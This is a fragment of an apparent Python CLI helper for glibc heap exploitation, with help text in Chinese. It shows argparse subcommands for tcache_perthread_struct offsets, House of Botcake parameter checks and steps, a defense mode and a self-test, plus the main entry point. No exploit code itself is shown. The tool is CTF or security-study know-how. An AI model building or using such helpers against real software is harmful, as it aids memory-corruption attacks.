    p.set_defaults(func=cmd_defense)

    p = sub.add_parser("perthread", help="tcache_perthread_struct 的 counts/entries 偏移")
    p.add_argument("--glibc", default=None)
    p.add_argument("--bits", type=int, default=64, choices=[32, 64])
    p.add_argument("--index", type=int, default=0)
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_perthread)

    p = sub.add_parser("botcake", help="House of Botcake 参数校验与步骤")
    p.add_argument("--size", type=lambda s: int(s, 0), default=None)
    p.add_argument("--count", type=int, default=None, help="tcache 里已有的个数（默认 7）")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_botcake)

    p = sub.add_parser("selftest", help="纯内存断言自检")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_selftest)
    return ap


def main(argv=None) -> int:
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(errors="replace")
        except (AttributeError, ValueError):
            pass
    ns = build_parser().parse_args(argv)
    try:
        return ns.func(ns)
    except HelperError as exc:
        print("[错误] %s" % exc, file=sys.stderr)
        return 2


if __name__ == "__main__":
    sys.exit(main())
